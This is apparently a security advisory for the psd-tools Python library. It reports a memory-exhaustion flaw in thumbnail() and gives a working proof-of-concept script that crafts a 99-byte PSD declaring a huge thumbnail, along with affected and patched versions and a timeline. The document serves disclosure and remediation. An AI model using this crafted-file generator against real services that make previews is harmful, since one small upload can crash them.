---
title: thumbnail() allocates from an unvalidated thumbnail size, allowing memory-exhaustion DoS
summary: A 99-byte PSD can claim a huge thumbnail, and thumbnail() grabs the memory for all of it before checking, so one tiny upload can crash a service that makes previews.
ghsa: GHSA-7m55-42q7-888r
repo: psd-tools/psd-tools
severity: high
cvss: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H
score: 7.5
cwes: [CWE-789]
ecosystem: pypi
packages:
  - { name: psd-tools, affected: '<= 1.20.0', patched: '>= 1.21.0' }
fixes:
  - https://github.com/psd-tools/psd-tools/commit/13f3514142f0d537eaa61288063d50c50ece248b
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: kyamagu, role: remediation_developer }
timeline:
  - { date: 2026-09-26, event: reported }
  - { date: 2026-09-28, event: triaged }
  - { date: 2026-09-28, event: patched }
  - { date: 2026-09-28, event: released, note: 1.21.0 }
  - { date: 2026-09-30, event: published }
links:
  - { label: 1.21.0 release notes, url: 'https://github.com/psd-tools/psd-tools/releases/tag/v1.21.0' }
---

## Summary

`PSDImage.thumbnail()` builds the embedded thumbnail with `Image.frombytes("RGBX", (width, height), ...)`, where `width` and `height` come straight from the thumbnail image-resource header. Pillow allocates the whole `width * height * 4` output buffer before it checks how much pixel data was actually supplied, so a tiny file can force an arbitrarily large allocation.

The whole-document pixel paths already guard against this. They run `check_pixel_size()` (which caps each axis at 30000 and honours `max_alloc_bytes`) before allocating. `convert_thumbnail_to_pil` has no such check, so a caller who reaches for `thumbnail()` gets none of that protection. `ThumbnailResource.read` takes the dimensions as unsigned 32-bit values and never compares them to the resource's own byte length, so each can be up to 65535 (a ~17 GB buffer) while the file itself stays a few hundred bytes.

## Proof of concept

A 99-byte PSD whose thumbnail resource declares 15000x15000 forces a 900 MB allocation, and 25000x25000 forces about 2.5 GB. Reproduced against `psd-tools==1.20.0` with `pillow==12.3.0` from PyPI.

```python
import struct
from psd_tools import PSDImage

def build(w, h):
    header = b"8BPS" + struct.pack(">H", 1) + b"\x00" * 6 + struct.pack(">H", 3) \
        + struct.pack(">I", 1) + struct.pack(">I", 1) + struct.pack(">H", 8) + struct.pack(">H", 3)
    payload = struct.pack(">6I2H", 0, w, h, 0, 16, 16, 24, 1) + b"\x00" * 16
    block = b"8BIM" + struct.pack(">H", 1036) + b"\x00\x00" + struct.pack(">I", len(payload)) + payload
    resources = struct.pack(">I", len(block)) + block
    return header + struct.pack(">I", 0) + resources + struct.pack(">I", 0) + b"\x00\x00" + b"\x00\x00\x00"

open("mal.psd", "wb").write(build(15000, 15000))   # 99 bytes on disk
PSDImage.open("mal.psd").thumbnail()               # allocates ~900 MB, then raises
```

Peak RSS reached 902 MB here. Under a 1.1 GB memory limit the 25000x25000 variant raised `MemoryError` and took the process down.

## Impact

A service that opens untrusted PSD files and pulls their thumbnail (a common preview step) can be crashed, or pushed into heavy swapping, by one small upload. It's the same allocation class as GHSA-8q6g, just in a parser path the document-level guard doesn't cover.
